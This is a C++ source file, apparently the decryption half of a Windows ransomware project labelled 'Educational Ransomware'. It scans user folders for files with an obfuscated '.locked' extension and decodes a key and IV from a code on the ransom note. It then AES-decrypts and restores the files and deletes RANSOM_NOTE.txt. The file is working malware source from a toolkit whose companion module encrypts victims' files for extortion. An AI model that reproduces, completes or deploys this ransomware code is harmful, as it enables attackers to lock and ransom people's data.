#include "crypto_utils.h"
#include <iostream>
#include <fstream>
#include <vector>
#include <string>
#include <windows.h>

// Decrypt a single file
bool decryptFile(const std::string& filePath, const unsigned char* key, const unsigned char* iv) {
    try {
        // Read encrypted file
        std::vector<unsigned char> ciphertext;
        if (!FileOps::readFile(filePath, ciphertext)) {
            return false;
        }
        
        // Decrypt
        std::vector<unsigned char> plaintext;
        if (!Crypto::decryptAES(ciphertext, key, iv, plaintext)) {
            return false;
        }
        
        // Determine original filename (remove .locked extension)
        std::string originalPath = filePath;
        std::string lockedExt = ObfStr::getExtension();
        size_t extPos = originalPath.rfind(lockedExt);
        
        if (extPos != std::string::npos && extPos == originalPath.length() - lockedExt.length()) {
            originalPath = originalPath.substr(0, extPos);
        } else {
            // If somehow the extension is wrong, just add .decrypted
            originalPath = filePath + ".decrypted";
        }
        
        // Write decrypted file
        if (!FileOps::writeFile(originalPath, plaintext)) {
            return false;
        }
        
        // Delete encrypted file
        FileOps::deleteFile(filePath);
        
        return true;
    } catch (...) {
        return false;
    }
}

// Find all encrypted files
void findEncryptedFiles(const std::string& directory, std::vector<std::string>& files) {
    WIN32_FIND_DATAA findData;
    std::string searchPath = directory + "\\*";
    HANDLE hFind = FindFirstFileA(searchPath.c_str(), &findData);
    
    if (hFind == INVALID_HANDLE_VALUE) return;
    
    std::string lockedExt = ObfStr::getExtension();
    
    do {
        std::string fileName = findData.cFileName;
        if (fileName == "." || fileName == "..") continue;
        
        std::string fullPath = directory + "\\" + fileName;
        
        if (findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            // Recurse into subdirectory
            findEncryptedFiles(fullPath, files);
        } else {
            // Check if file has .locked extension
            if (fileName.length() > lockedExt.length() &&
                fileName.substr(fileName.length() - lockedExt.length()) == lockedExt) {
                files.push_back(fullPath);
            }
        }
    } while (FindNextFileA(hFind, &findData));
    
    FindClose(hFind);
}

// Main decryption routine
int performDecryption(const std::string& encryptionCode) {
    std::cout << "Initializing decryption system..." << std::endl;
    
    // Decode the encryption code
    std::vector<unsigned char> keyData = Crypto::base64Decode(encryptionCode);
    
    if (keyData.size() != 48) { // 32 bytes key + 16 bytes IV
        std::cout << "Error: Invalid encryption code format!" << std::endl;
        std::cout << "Expected 48 bytes, got " << keyData.size() << " bytes." << std::endl;
        return 1;
    }
    
    // Extract key and IV
    unsigned char key[32];
    unsigned char iv[16];
    
    memcpy(key, keyData.data(), 32);
    memcpy(iv, keyData.data() + 32, 16);
    
    std::cout << "Encryption code validated." << std::endl;
    
    // Get target directories
    std::vector<std::string> targetDirs = FileOps::getUserFolders();
    
    // Find all encrypted files
    std::vector<std::string> allFiles;
    for (const auto& dir : targetDirs) {
        std::cout << "Scanning: " << dir << std::endl;
        findEncryptedFiles(dir, allFiles);
    }
    
    std::cout << "Found " << allFiles.size() << " encrypted files." << std::endl;
    
    if (allFiles.empty()) {
        std::cout << "No encrypted files found. Exiting." << std::endl;
        return 0;
    }
    
    // Decrypt files
    int successCount = 0;
    int failCount = 0;
    
    for (size_t i = 0; i < allFiles.size(); i++) {
        const std::string& file = allFiles[i];
        
        if (decryptFile(file, key, iv)) {
            successCount++;
            if (i % 10 == 0) {
                std::cout << "Progress: " << i << "/" << allFiles.size() << std::endl;
            }
        } else {
            failCount++;
            std::cout << "Failed to decrypt: " << file << std::endl;
        }
    }
    
    std::cout << std::endl;
    std::cout << "Decryption complete!" << std::endl;
    std::cout << "Successfully decrypted: " << successCount << " files" << std::endl;
    std::cout << "Failed: " << failCount << " files" << std::endl;
    
    // Clean up ransom note
    std::string desktopPath = FileOps::getDesktopPath();
    if (!desktopPath.empty()) {
        std::string notePath = desktopPath + "\\RANSOM_NOTE.txt";
        if (FileOps::fileExists(notePath)) {
            FileOps::deleteFile(notePath);
            std::cout << "Ransom note removed." << std::endl;
        }
    }
    
    return 0;
}

// Entry point
int main(int argc, char* argv[]) {
    std::cout << "=== Educational Ransomware - Decryption Module ===" << std::endl;
    std::cout << "=== FOR EDUCATIONAL PURPOSES ONLY ===" << std::endl;
    std::cout << std::endl;
    
    std::string encryptionCode;
    
    // Check if encryption code was provided as argument
    if (argc > 1) {
        encryptionCode = argv[1];
    } else {
        // Prompt for encryption code
        std::cout << "Enter the encryption code from the ransom note: ";
        std::getline(std::cin, encryptionCode);
    }
    
    // Trim whitespace
    encryptionCode.erase(0, encryptionCode.find_first_not_of(" \t\n\r"));
    encryptionCode.erase(encryptionCode.find_last_not_of(" \t\n\r") + 1);
    
    if (encryptionCode.empty()) {
        std::cout << "Error: No encryption code provided!" << std::endl;
        std::cout << std::endl;
        std::cout << "Usage: " << argv[0] << " <ENCRYPTION_CODE>" << std::endl;
        std::cout << "   or: " << argv[0] << " (then enter code when prompted)" << std::endl;
        return 1;
    }
    
    std::cout << std::endl;
    std::cout << "Using encryption code: " << encryptionCode.substr(0, 20) << "..." << std::endl;
    std::cout << std::endl;
    
    int result = performDecryption(encryptionCode);
    
    std::cout << std::endl;
    std::cout << "Press Enter to exit...";
    std::cin.get();
    
    return result;
}
